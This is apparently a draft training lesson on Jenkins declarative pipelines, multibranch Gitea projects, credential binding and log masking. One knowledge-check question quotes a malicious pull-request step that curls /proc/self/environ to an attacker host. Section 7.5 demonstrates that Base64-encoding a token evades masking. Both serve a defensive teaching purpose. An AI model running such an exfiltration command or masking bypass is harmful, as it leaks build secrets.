---
id: C11-L12
course: C11
module: C11-M4
title: Declarative pipelines and multibranch projects
level: intermediate
type: hands-on
estimated_minutes: 180
prerequisites: [C11-L11]
environment: local-containers
cost: "Free. The C11-LAB11 stack (Jenkins, two agents, Gitea) on a Docker host; no accounts."
tools: ["Ubuntu Server 24.04 LTS (VM, WSL2 or native)", "Jenkins LTS on Java 21 from C11-LAB11", "Pipeline, Credentials Binding, JUnit, Coverage and Gitea plugins", "Node.js 24 and .NET 10 SDK on the agents"]
diagrams: []
labs: [C11-LAB12]
deprecations: []
status: draft
last_reviewed: 2026-11-17
validated_on: null
---

# Declarative pipelines and multibranch projects

## 1. Lesson introduction

The test job from the last lesson was created by a script and runs one command. Real delivery needs more: lint and tests running side by side, test and coverage reports that stay attached to the build, a token the build may use but must never print, and a separate build for every branch and every pull request without anyone creating a job by hand. The current Jenkins job for `inventory-api` has none of that: it is a freestyle job with sixty lines of shell pasted into a text box, edited in the browser, with no history of who changed it.

Jenkins answers with the **Jenkinsfile**: the pipeline written as a text file that lives in the repository next to the code. In this lesson you write **declarative** Jenkinsfiles, run stages on purpose-built agents and in parallel, publish reports, bind credentials safely, and let a **multibranch** project discover branches and pull requests in Gitea and build each one.

**The problem this lesson solves:** a pipeline that is reviewed like code, runs per branch and per pull request, reports test results, and handles secrets without leaking them.

## 2. Prerequisites

- C11-L11: a running Jenkins controller with zero executors, agents `agent-node` (label `node`) and `agent-dotnet` (label `dotnet`), and Gitea with webhooks.
- C11-L03 and C11-L05: what a pipeline does for a Node.js service (lint, test, build, package) and why a green run with zero tests is a failure.
- Git: branches and pull requests (C09).
- Reading Groovy-like syntax: curly braces, quoted strings, method calls without parentheses. You do not need to know Groovy.

**Self-check:**

1. Why does the controller run no builds? (Build code is untrusted and could harm or read the controller; zero executors forces work onto agents.)
2. What does a webhook do that polling does not? (It pushes the event as it happens instead of waiting for the next poll.)
3. What is the difference between `npm install` and `npm ci`? (`npm ci` installs exactly what the lock file says and fails if it disagrees.)

## 3. Learning objectives

By the end of this lesson you will be able to:

1. Write declarative Jenkinsfiles with agents, stages, steps, post conditions, options and parameters.
2. Run stages in purpose-built containers and in parallel.
3. Use the credentials binding plugin so secrets never appear in logs or Jenkinsfiles.
4. Configure multibranch pipelines that build branches and pull requests automatically.

## 4. Conceptual explanation

### 4.1 Pipeline as code, and the two syntaxes

A **Pipeline** in Jenkins is a build described in a program, executed by the Pipeline plugin suite. A file called `Jenkinsfile` in the root of a repository holds it. Two syntaxes exist:

- **Declarative**: a fixed structure (`pipeline { agent ...; stages { stage(...) { steps { ... } } } }`) that Jenkins validates *before* running. It is limited on purpose, which makes it readable and checkable. Use it for almost everything.
- **Scripted**: free-form Groovy starting with `node { ... }`. It allows loops and arbitrary logic, and it fails at run time rather than at start. Use it only inside a `script { }` block of a declarative pipeline or in a shared library (C11-L13) when you truly need programming.

Both run on the **Pipeline engine**, which executes Groovy in a special mode that can survive a controller restart (CPS: continuation-passing style). The practical consequences:

- The Groovy part of a Jenkinsfile runs **on the controller**. Keep it small: decisions and orchestration. Work (compile, test, copy) belongs in `sh` steps that run on the agent.
- Not every Groovy construct works in a pipeline (some closures and non-serialisable objects fail). If a clever snippet misbehaves, move the logic to a shell script in the repository and call it.
- Shell steps are `sh` on Linux and macOS agents (`bat` or `powershell` on Windows).

### 4.2 The skeleton

```groovy
pipeline {
  agent { label 'node' }
  options { timeout(time: 15, unit: 'MINUTES'); timestamps() }
  environment { APP_NAME = 'orders-api' }
  stages {
    stage('Test') {
      steps { sh 'npm test' }
    }
  }
  post { always { echo 'done' } }
}
```

- `pipeline { }` is mandatory and appears once.
- `agent` says where the work runs. `agent { label 'node' }` picks an agent carrying that label. `agent any` allows any node (including the controller, if it had executors: another reason for zero executors). `agent none` at the top means "each stage declares its own agent".
- `stages` contains one or more `stage('name')`. A stage contains `steps` (what to do) and optionally `agent`, `environment`, `when`, `options`, `post`, `parallel`.
- `steps` are the actions: `sh`, `echo`, `junit`, `archiveArtifacts`, `withCredentials`, `input`, and hundreds more from plugins.
- `post` runs after the stages or after a stage, depending on its location.

### 4.3 Post conditions

`post` blocks run according to the result. The common conditions:

| Condition | Runs when |
|---|---|
| `always` | Every time |
| `success` / `failure` | The run succeeded / failed |
| `unstable` | Tests failed but the build did not error (result UNSTABLE) |
| `changed` | The result differs from the previous run's |
| `fixed` / `regression` | Success after failure / failure after success |
| `aborted` | A person or a timeout stopped it |
| `cleanup` | Last, after all other conditions, whatever the result |

Put `junit` in `always` (so a failed run still publishes its test report) and `cleanWs()` in `cleanup` (so the workspace is removed even when something above fails).

### 4.4 Options, parameters, environment, when

**options** adjust the run: `timeout(time: 15, unit: 'MINUTES')` aborts a hung build; `timestamps()` prefixes log lines; `buildDiscarder(logRotator(numToKeepStr: '20'))` limits stored history (disk exhaustion is a classic outage, see C11-L14); `disableConcurrentBuilds(abortPrevious: true)` stops an older build of the same branch when a newer commit arrives; `skipDefaultCheckout()` turns off the automatic checkout when you want to control it.

**parameters** let a person supply values when starting a build manually: `booleanParam`, `string`, `choice`. In a multibranch project, parameters appear after the first run has defined them. Do not make a deployment depend on a free-text parameter; use a `choice`.

**environment** sets variables for all steps (or one stage): `APP_NAME = 'orders-api'`. Jenkins also provides built-in variables such as `BUILD_NUMBER`, `JOB_NAME`, `NODE_NAME`, `WORKSPACE`, and in multibranch builds `BRANCH_NAME`, and for pull requests `CHANGE_ID`, `CHANGE_BRANCH` and `CHANGE_TARGET`.

**when** makes a stage conditional: `when { branch 'main' }`, `when { changeRequest() }` (only pull requests), `when { expression { params.VERBOSE_TESTS } }`, `when { not { branch 'main' } }`. A skipped stage shows as skipped, not failed.

### 4.5 Agents in containers, parallel and matrix

Section 4.6 of the last lesson separated two meanings of "Docker agent". Here is the second: the Jenkinsfile asks for a container.

```groovy
stage('Test') {
  agent { docker { image 'node:24-bookworm-slim' } }
  steps { sh 'npm ci && npm test' }
}
```

Jenkins starts that container on an agent that has Docker, mounts the workspace, runs the steps inside it, and removes it. The toolchain is then described *in the repository* rather than on the agent. The price: the agent needs the Docker CLI and access to the Docker socket, and access to the socket is effectively root on that host. A build that can start containers can read what other containers hold. That is acceptable on a lab host and a deliberate decision on a shared one; alternatives are pre-built agent images per toolchain (what the lab does) or Kubernetes pod agents (C15).

**parallel** runs stages side by side to shorten the pipeline:

```groovy
stage('Verify') {
  failFast true
  parallel {
    stage('Lint')  { steps { sh 'node --check server.js' } }
    stage('Tests') { steps { sh 'npm test' } }
  }
}
```

`failFast true` aborts the sibling stages when one fails. Parallel stages on the *same agent* share a workspace, so they must not write to the same files (two `dotnet` commands both writing `obj/` will corrupt each other). Give each its own agent, or run them in sequence.

**matrix** runs one set of stages for every combination of axes (for example Node 22 and 24, or two operating systems):

```groovy
matrix {
  axes { axis { name 'NODE_VERSION'; values '22', '24' } }
  stages { stage('Test') { steps { echo "testing on Node ${NODE_VERSION}" } } }
}
```

### 4.6 Credentials: binding, helpers and the limits of masking

Secrets never go in the Jenkinsfile. They live in the Jenkins **credentials store** (created by JCasC, a script or the UI) and the pipeline refers to them by **ID**.

```groovy
withCredentials([string(credentialsId: 'deploy-token', variable: 'DEPLOY_TOKEN')]) {
  sh 'curl -fsS -H "Authorization: Bearer $DEPLOY_TOKEN" https://registry.example.test/ping'
}
```

`withCredentials` binds the secret to an environment variable **only inside the block**. Other binding types: `usernamePassword(credentialsId: 'x', usernameVariable: 'U', passwordVariable: 'P')`, `file(...)`, `sshUserPrivateKey(...)`. The `environment` block has the shorthand `TOKEN = credentials('deploy-token')`; for a username and password credential it also defines `TOKEN_USR` and `TOKEN_PSW`.

Three rules that matter more than the syntax:

1. **Use single quotes around the `sh` script.** In Groovy, double-quoted strings interpolate `$VARIABLE` *before* the shell runs, which puts the secret into the Groovy process, into the process list and into warnings. With single quotes the shell reads the environment variable and Jenkins never interpolates it. Jenkins prints a warning when a secret is interpolated in a double-quoted string.
2. **Masking is a text replacement, not a vault.** Jenkins replaces the exact secret value in the console log with `****`. It cannot mask a *transformed* value: the Base64 of the token, the token with a character removed, a JSON blob containing it, or the same value written to a file that is archived. Masking also does nothing about the secret being visible in `/proc`, in `env` output captured by an artifact, or in a core dump. Never print secrets, never run `env` in a log, never archive files that contain them.
3. **Scope the credential.** A credential defined at the root is visible to every job. Put credentials in a folder (or the organisation folder) so only its projects see them, and use a separate credential per purpose.

### 4.7 Reports, stash and artifacts

- `junit 'path/*.xml'` reads JUnit XML test results, shows a trend and test list, and sets the build UNSTABLE when tests fail. The test tool must produce JUnit XML (Node's built-in runner has a JUnit reporter; for .NET use a JUnit logger package).
- `recordCoverage tools: [[parser: 'COBERTURA', pattern: '**/coverage.cobertura.xml']]` (Coverage plugin) publishes coverage and can enforce thresholds.
- `archiveArtifacts artifacts: '*.tgz', fingerprint: true` stores files with the build on the controller. Use it for small outputs. Large or long-lived artifacts go to an artifact repository such as Nexus (C11-L06, C11-L13).
- `stash` / `unstash` pass files between stages that run on different agents: `stash name: 'build', includes: 'dist/**'` then `unstash 'build'`. Stashes go through the controller and are meant for small sets of files and the life of one build.

### 4.8 Multibranch pipelines

A **multibranch pipeline** is a folder that scans a repository, creates one job for each branch that contains a `Jenkinsfile`, and removes the job when the branch is deleted. With the **Gitea** plugin you create an **Organization Folder**: it scans every repository of an owner, creates a multibranch project for each repository that has a Jenkinsfile, creates jobs for branches and **pull requests**, registers the webhooks, and reports each build's result to Gitea as a **commit status** that appears on the pull request (the "checks"). A branch protection rule in Gitea can then require the status before merging.

Points to know:

- A pull request build normally builds the **merge result** of the PR into its target (or the PR head, depending on the discovery strategy). The environment variables `CHANGE_ID` and `CHANGE_TARGET` tell the Jenkinsfile it is a PR.
- **Trust.** A pull request can change the Jenkinsfile. Jenkins therefore builds PRs from forks with the Jenkinsfile *from the target branch* by default and only for trusted authors (trust levels are a setting of the branch source). Never give PR builds from untrusted contributors access to deployment credentials: those belong in stages guarded by `when { branch 'main' }` and in credentials scoped to protected jobs.
- Jobs for deleted branches are removed after the next scan; the build history goes with them.

### 4.9 Declarative or scripted, and the Groovy sandbox

Jenkins runs the Groovy of a Jenkinsfile from an ordinary repository in a **sandbox**: only methods on an allow-list may be called. A call outside it fails with `Scripts not permitted to use method ...`, and an administrator may approve the *signature* under Manage Jenkins, "In-process Script Approval". Approve with care: a signature such as `new java.io.File(String)` or `groovy.lang.Script.evaluate` gives the pipeline file-system or code-execution power on the controller. When a script needs unsafe methods, the safer answer is to move the logic into a shell script on the agent, or into a reviewed shared library (C11-L13). Section 9 of this lesson and C11-L14 show how to read and handle rejections.

### 4.10 What changed: Blue Ocean

Older tutorials open pipelines in **Blue Ocean**, a separate visual interface. It is no longer developed; the plugin is in maintenance only. Use the standard job pages (Stage View or the Pipeline Graph View plugin), and do not rely on Blue Ocean's visual editor to write pipelines: write the Jenkinsfile in a text editor and validate it with the built-in linter (section 7.1).

## 5. Architecture and working principles

### 5.1 What runs where

```text
Controller (JVM, 0 executors)             Agent (agent-node, label node)
-----------------------------             ------------------------------
 reads Jenkinsfile                          clones repository into workspace
 runs the Groovy: stages, when, post  --->  runs each sh step as a process
 queues the build for a label               writes files, JUnit XML, tarballs
 stores logs, results, archived files <---  streams log lines, sends results
```

The controller walks the pipeline step by step and hands each `sh` to the agent that was allocated for the enclosing `agent` block. If the controller restarts mid-build, the pipeline can resume at the next step because its state is saved (the shell command running on the agent at that moment is usually lost). This is why Jenkinsfile logic must be deterministic and free of non-serialisable objects.

### 5.2 One build, step by step

1. A push, or a pull request event, reaches Jenkins by webhook; the organisation folder (or a scan) finds the branch or PR and creates or updates its job.
2. The job is queued with the label from `agent { label ... }`. If no online agent has the label the build waits, and the queue says "waiting for next available executor" or "no node with label".
3. On the allocated executor Jenkins creates (or reuses) a **workspace** directory and performs the **checkout** of the exact commit (`checkout scm`, done automatically in declarative pipelines unless `skipDefaultCheckout`).
4. Stages run in order. Parallel branches get separate executors if they declare an agent, otherwise the same one.
5. After each stage and at the end, `post` blocks run according to the result.
6. Jenkins stores the console log, test results, coverage and archived artifacts, applies the build discarder, and reports the result to Gitea as a commit status.

### 5.3 Where each setting lives

| Concern | Lives in | Changed by |
|---|---|---|
| Stages, steps, options, parameters | `Jenkinsfile` in the repository | Pull request |
| Which repositories and branches are discovered, trust levels | The organisation folder (could be created by JCasC or Job DSL) | Administrator |
| Credentials | Jenkins credentials store, created by JCasC | Administrator |
| Tool versions | Agent image, or `agent { docker }` image named in the Jenkinsfile | Platform team or the repository |
| Result visible to reviewers | Commit status in Gitea | Jenkins (automatically) |

The practical gain over a freestyle job: the pipeline changes through the same review as the code it builds, and an old commit can be rebuilt with the Jenkinsfile it had then.

## 6. Real-world engineering examples

**A PR that breaks the pipeline.** A developer edits the Jenkinsfile in a pull request to skip the tests "temporarily". For trusted authors the PR build uses their Jenkinsfile, and the review of the diff is the control. For authors who are not trusted (a fork), Jenkins uses the Jenkinsfile from the target branch, so the change cannot affect that build. The platform team also protects `main` with a required status check.

**Fast feedback.** `inventory-api` took 11 minutes in a single sequential stage. Splitting restore, format check, build and test across stages did not shorten it by itself; what did was caching NuGet packages on the agent's persistent volume and running the format check only when `.cs` files changed with `when { changeset '**/*.cs' }`. (Numbers here are illustrative; measure your own, as in C11-L27.)

**A token in a log.** A build printed `env | sort` to "see the variables" during debugging. The deploy token was masked, but the pipeline also wrote `AUTH=$(echo -n "user:$TOKEN" | base64)` to the log, and that Base64 string was *not* masked. The team rotated the token, deleted the build, forbade `env` and `set -x` around credential blocks, and added a secret scanner to the pipeline (C21-L04).

**Branch build clean-up.** A repository with 300 stale branches created 300 jobs and filled the disk with workspaces. The team set "orphaned item strategy" to keep a few days of history, a build discarder on every Jenkinsfile, and `cleanWs()` in `post { cleanup }`.

## 7. Technical demonstration

Commands are for Ubuntu 24.04 with the C11-LAB11 stack running; the Jenkinsfiles are the reference ones in `labs/LAB12_.../files/solution/`. The Jenkins, Gitea and Docker steps were **not executed** during authoring (no Docker host). What *was* run locally: the Node.js and .NET parts of the stand-in repositories (section 7.6).

### 7.1 Validate a Jenkinsfile before pushing

Declarative syntax can be linted by the controller. Create an API token for `admin` (user menu, Security, "Add new Token"), then:

```bash
curl -s -u "admin:$JENKINS_API_TOKEN" \
  -F "jenkinsfile=<Jenkinsfile" \
  http://localhost:8080/pipeline-model-converter/validate
```

```text
Jenkinsfile successfully validated.
```

A syntax error returns a message naming the line, for example `WorkflowScript: 12: Expected a step @ line 12, column 7`. Using an API token (not the password) means no CSRF crumb is needed. The linter checks structure only: it does not know whether a credential ID, a label or a tool exists.

### 7.2 The orders-api Jenkinsfile, explained

```groovy
pipeline {
  agent { label 'node' }
  options {
    timeout(time: 15, unit: 'MINUTES')
    timestamps()
    buildDiscarder(logRotator(numToKeepStr: '20', artifactNumToKeepStr: '5'))
    disableConcurrentBuilds(abortPrevious: true)
  }
  environment { APP_NAME = 'orders-api' }
  stages {
    stage('Verify') {
      failFast true
      parallel {
        stage('Lint')       { steps { sh 'node --check server.js' } }
        stage('Unit tests') {
          steps {
            sh 'node --test --test-reporter=spec --test-reporter-destination=stdout --test-reporter=junit --test-reporter-destination=junit.xml test/'
          }
          post { always { junit allowEmptyResults: false, testResults: 'junit.xml' } }
        }
      }
    }
    stage('Credential check') {
      steps {
        withCredentials([string(credentialsId: 'deploy-token', variable: 'DEPLOY_TOKEN')]) {
          sh 'test -n "$DEPLOY_TOKEN" && echo "deploy token is present (length ${#DEPLOY_TOKEN})"'
        }
      }
    }
    stage('Package') {
      steps {
        sh 'tar czf "$APP_NAME-$BUILD_NUMBER.tgz" server.js package.json'
        archiveArtifacts artifacts: '*.tgz', fingerprint: true, onlyIfSuccessful: true
      }
    }
  }
  post { cleanup { cleanWs() } }
}
```

What to notice: `node --check` is a deliberately tiny "lint" (it parses the file); the test command writes a readable report to the console and JUnit XML to a file at the same time (two reporters, each with a destination: this needs a Node.js version with the JUnit reporter; it was run on Node v26 here, and the lab agent image uses Node 24); `allowEmptyResults: false` makes a run with **no** test results fail instead of passing silently (the green-but-empty failure from C11-L05); the credential stage prints the length, never the value; and `cleanup` always removes the workspace.

### 7.3 The inventory-api Jenkinsfile, explained

```groovy
pipeline {
  agent { label 'dotnet' }
  environment {
    DOTNET_CLI_HOME = "${WORKSPACE}/.dotnet"
    NUGET_PACKAGES  = "${WORKSPACE}/.nuget"
  }
  stages {
    stage('Restore')      { steps { sh 'dotnet restore --locked-mode' } }
    stage('Format check') { steps { sh 'dotnet format --verify-no-changes --no-restore' } }
    stage('Build')        { steps { sh 'dotnet build -c Release --no-restore' } }
    stage('Test') {
      steps {
        sh '''
          dotnet test -c Release --no-build \
            --logger "junit;LogFilePath=$WORKSPACE/results/junit.xml" \
            --collect:"XPlat Code Coverage" \
            --results-directory "$WORKSPACE/results"
        '''
      }
      post {
        always {
          junit allowEmptyResults: false, testResults: 'results/junit.xml'
          recordCoverage tools: [[parser: 'COBERTURA', pattern: 'results/**/coverage.cobertura.xml']]
        }
      }
    }
  }
}
```

Notes: `--locked-mode` makes restore fail if the lock file does not match the project (reproducibility, C11-L04); `DOTNET_CLI_HOME` and `NUGET_PACKAGES` keep the tool's files inside the workspace, because the agent user's home may not be writable or shared; the multi-line `sh '''...'''` keeps backslash continuations for the shell (single-quoted Groovy string, so `$WORKSPACE` is read by the shell); `format` and `build` run in sequence on purpose, since both touch the same project files.

### 7.4 Binding rules compared

```groovy
// WRONG: Groovy interpolates the secret into the command line before the shell sees it
sh "curl -H 'Authorization: Bearer ${DEPLOY_TOKEN}' https://registry.example.test/ping"

// RIGHT: single quotes, the shell reads the environment variable
sh 'curl -fsS -H "Authorization: Bearer $DEPLOY_TOKEN" https://registry.example.test/ping'
```

With the right form, the console shows the command text with the variable *name*, and any output containing the secret is replaced with `****`. With the wrong form Jenkins prints a warning that a secret was interpolated.

### 7.5 What masking does and does not hide

Inside `withCredentials`:

```groovy
sh 'echo "token: $DEPLOY_TOKEN"'                 // log shows: token: ****
sh 'echo -n "$DEPLOY_TOKEN" | base64'            // log shows the Base64 text: NOT masked
```

Run both in a scratch branch to see it, then delete that build. The second line is the leak path from section 6: any transformation produces a different string that the exact-match masking does not recognise.

### 7.6 What was run locally during authoring

```bash
cd labs/LAB12_Multibranch_CI_For_Orders_Api_And_Inventory_Api/files/orders-api
node --check server.js                      # lint stage
npm test                                    # 2 tests pass
cd ../inventory-api
dotnet restore --locked-mode                # succeeds
dotnet build -c Release --no-restore        # 0 warnings, 0 errors
dotnet test -c Release --no-build --logger "junit;LogFilePath=junit.xml"
dotnet format --verify-no-changes           # exit code 0
```

```text
Passed!  - Failed:     0, Passed:     6, Skipped:     0, Total:     6
```

(.NET SDK 10.0.403, Node.js v26 on the authoring Windows machine; the agents use Node.js 24 and the .NET 10 SDK image, so minor differences are possible.)

### 7.7 Common errors in this demonstration

- `WorkflowScript: ... Expected a step` or `Undefined section`: structure error; run the linter (7.1).
- `No such DSL method 'recordCoverage' found`: the Coverage plugin is not installed. Add `coverage` to `plugins.txt` and rebuild (C11-L11).
- `ERROR: Could not find credentials entry with ID 'deploy-token'`: the credential is not defined, or lives in a folder the job cannot see.
- `Scripts not permitted to use method ...`: sandbox rejection (section 9).
- `groovy.lang.MissingPropertyException: No such property: X`: a variable used outside its scope; `environment` variables are read with `env.X` in Groovy code and `$X` in shell.
- `java.io.NotSerializableException`: a non-serialisable object kept across steps in a `script` block; move that logic into a shell script.

## 8. Hands-on lab

**C11-LAB12: Multibranch CI for orders-api and inventory-api** (tier: local-containers, free, about 2 to 3 hours). Full instructions: `labs/LAB12_Multibranch_CI_For_Orders_Api_And_Inventory_Api/README.md`.

Summary: on the C11-LAB11 stack, `setup.sh` adds a `deploy-token` credential through JCasC and pushes the two stand-in repositories to Gitea without Jenkinsfiles. You write the Jenkinsfiles (parallel lint and tests, JUnit and coverage, credential binding, a PR-only stage, archived output), create a Gitea **Organization Folder** in the Jenkins UI so branches and pull requests build, break a test deliberately to see the failure appear on the pull request in Gitea, and prove that the token is masked and that a transformed copy is not.

```bash
cd labs/LAB12_Multibranch_CI_For_Orders_Api_And_Inventory_Api
bash setup.sh      # needs the LAB11 stack
# write the Jenkinsfiles, create the organisation folder, push, open a PR; or: bash solution.sh
bash check.sh
bash cleanup.sh
```

**Honest status.** `lab.yaml` declares `automation: partial`. Scripts passed `bash -n`. The Node.js and .NET stand-ins were run locally (section 7.6). The Jenkins and Gitea behaviour (plugin symbols such as `recordCoverage`, the organisation folder, commit statuses) has **not** been executed here and may need small adjustments on a first run.

## 9. Common mistakes and troubleshooting

| Symptom | Likely cause | How to check and fix |
|---|---|---|
| Build waits forever: "no agent with label X" | Label typo or agent offline | Manage Jenkins, Nodes; compare labels |
| Tests failed but the build is green | `junit` missing, `\|\| true` in the shell, or the test command exits 0 on failure | Remove `\|\| true`; use `allowEmptyResults: false`; check exit codes |
| Tests did not run but the build is green | Test discovery found nothing | Look at the test command output; fail on zero tests |
| `Scripts not permitted to use method X` | Sandbox rejection | Read the exact signature; prefer a shell script or a shared library; if you approve, approve only that signature after reading what it allows |
| Secret appears in the log | Transformed value, `set -x`, `env` output, or interpolation | Rotate the secret, delete the build, remove the line; use single quotes |
| `withCredentials` variable empty | Wrong credential type (file vs string), wrong ID, or a folder-scoped credential not visible | Check type and scope in Manage Credentials |
| Parallel stages corrupt each other | Same workspace, same output folders | Separate agents/directories, or run sequentially |
| `docker: command not found` in `agent { docker }` | The agent has no Docker CLI | Use a pre-built toolchain agent, or install Docker on a dedicated agent |
| PR builds never start | "Discover pull requests" behaviour off, webhook not delivered, wrong event | Folder configuration; Gitea webhook "Recent deliveries" |
| Build discards history unexpectedly | `buildDiscarder` too aggressive | Adjust `numToKeepStr`; keep artifacts separately |
| A stage is "skipped" unexpectedly | `when` condition false | Print `env.BRANCH_NAME` and `env.CHANGE_ID` to see which branch the job thinks it is |

## 10. Best practices

- One `Jenkinsfile` per repository, reviewed like code; keep it short and push logic into scripts in the repository that you can run on a laptop.
- Use declarative syntax; confine `script { }` blocks to a few lines.
- Always set `timeout`, a build discarder and `cleanWs()` in `cleanup`.
- Publish test results in `post { always }`; fail on zero results.
- Bind credentials as narrowly as possible: smallest block, single-quoted shell, folder-scoped credentials, deploy credentials only in protected branches.
- Never print secrets or the environment; never use `set -x` inside a credentials block.
- Prefer pre-built toolchain agents or pinned container images; do not float tags.
- Make PR builds safe: untrusted PRs use the target branch's Jenkinsfile and get no secrets.
- Validate the Jenkinsfile with the linter before pushing, and use Replay only for experiments (it changes the executed script without a commit).
- Report results back to the pull request (commit status) and require them before merge.

## 11. Knowledge check

Answers are in `exercises/L12_answers.md`.

1. **(Multiple choice)** Where does the Groovy code of a declarative Jenkinsfile run?
   a) On the agent, in the shell  b) On the controller  c) In the browser  d) In the Gitea server

2. **(Multiple choice)** Which post condition runs last, whatever the result?
   a) `always`  b) `failure`  c) `cleanup`  d) `fixed`

3. **(Conceptual)** Explain the difference between `sh "echo ${TOKEN}"` and `sh 'echo $TOKEN'` inside `withCredentials`, and why the second is preferred.

4. **(Scenario)** A pipeline prints the output of `echo -n "$TOKEN" | base64` and the log shows the encoded string unmasked. Explain why and list the four steps of the response.

5. **(Scenario)** The `Test` stage of `inventory-api` is green, but the Tests tab shows "no tests". Give three possible causes and the configuration that would make this run fail.

6. **(Practical)** Write a `parallel` block with stages `Lint` and `Unit` that aborts the other stage if one fails.

7. **(Conceptual)** What does a multibranch Organization Folder create for a repository, and what does Jenkins send back to Gitea?

8. **(Scenario)** A contributor opens a pull request from a fork that edits the Jenkinsfile to `sh 'curl attacker.example.test -d @/proc/self/environ'`. Explain how Jenkins' multibranch trust model limits the damage and what else you configure.

9. **(Practical)** Write a stage that runs only for pull requests and prints the number of the pull request and its target branch.

10. **(Scenario)** A build log says `Scripts not permitted to use method java.io.File deleteDir`. Describe what you check before approving it and a safer alternative.

11. **(Conceptual)** Why is Blue Ocean not part of this course's workflow?

## 12. Practical assignment

**Scenario.** The platform team wants every Brewbase service to get the same pipeline behaviour on every branch and pull request. Deliver two working Jenkinsfiles and the multibranch setup.

**Requirements.** Complete **C11-LAB12** and in addition:

1. Both Jenkinsfiles use declarative syntax; set `timeout`, `timestamps`, a build discarder and `disableConcurrentBuilds`; and publish JUnit results in `post { always }` with `allowEmptyResults: false`.
2. `orders-api` runs lint and tests in parallel with `failFast`; `inventory-api` restores with `--locked-mode`, checks formatting, builds, tests and publishes coverage.
3. A PR-only stage prints the PR number and target branch (`when { changeRequest() }`).
4. A `deploy-token` stage uses `withCredentials` with single-quoted shell, and no log in the build history contains the token (show a `grep -rF` over the downloaded console logs).
5. Gitea shows a failing check on a pull request that contains a failing test and a passing one after the fix (screenshots or the API response of `.../commits/<sha>/status`).
6. Write `PIPELINE.md` (under 250 words): which stage you would move into a shared library (C11-L13) and why; what a malicious pull request could try in your setup and which setting stops it.
7. `bash check.sh` prints PASS for every check.

Acceptance: all checks pass; the deliberate-failure demonstration is documented; no secret is in any log or repository file. Hints: `exercises/L12_hints.md`. Reference solution: `exercises/L12_solution.md`.

## 13. Lesson summary

- A Jenkinsfile in the repository defines the pipeline: reviewed, versioned, rebuildable. Use **declarative** syntax; use `script` and scripted pipelines sparingly.
- The Groovy runs on the controller; heavy work belongs in `sh` steps on agents.
- Structure: `pipeline`, `agent`, `stages`, `stage`, `steps`, `post`; options (`timeout`, `timestamps`, `buildDiscarder`, `disableConcurrentBuilds`), parameters, environment and `when`.
- `post` conditions: `always`, `success`, `failure`, `unstable`, `changed`, `cleanup` (last).
- Run stages in parallel (separate workspaces!), in matrices, and in containers (`agent docker`, which needs the Docker socket: a security decision).
- Bind credentials with `withCredentials`, single quotes, narrow scope; masking replaces the exact value only, so transformations, `env` and `set -x` leak.
- Publish `junit` and `recordCoverage`, archive small artifacts, use `stash` for small intra-build hand-offs.
- Multibranch and Organization Folders build every branch and pull request and report commit statuses to Gitea; PRs from untrusted contributors must not get secrets.
- The sandbox blocks unsafe methods; approve signatures only after reading what they allow. Blue Ocean is no longer developed.

**Next:** C11-L13 puts shared libraries, Nexus, scanning, SSH deployment and approvals into one pipeline for `orders-api`.

## 14. Further learning

All optional.

- **Jenkins User Documentation** (Jenkins project, CD Foundation): the Pipeline book, the declarative syntax reference and the credentials binding pages. https://www.jenkins.io/doc/
- **Jenkins Zero to Hero** (Abhishek Veeramalla, community): a free end-to-end Jenkins project with Docker agents; read its tool versions critically. https://github.com/iam-veeramalla/Jenkins-Zero-To-Hero
- **OWASP Top 10 CI/CD Security Risks** (OWASP Foundation): pipeline-poisoning and credential-hygiene risks that apply to the trust rules in section 4.8. https://owasp.org/projects/top-10-cicd-security-risks
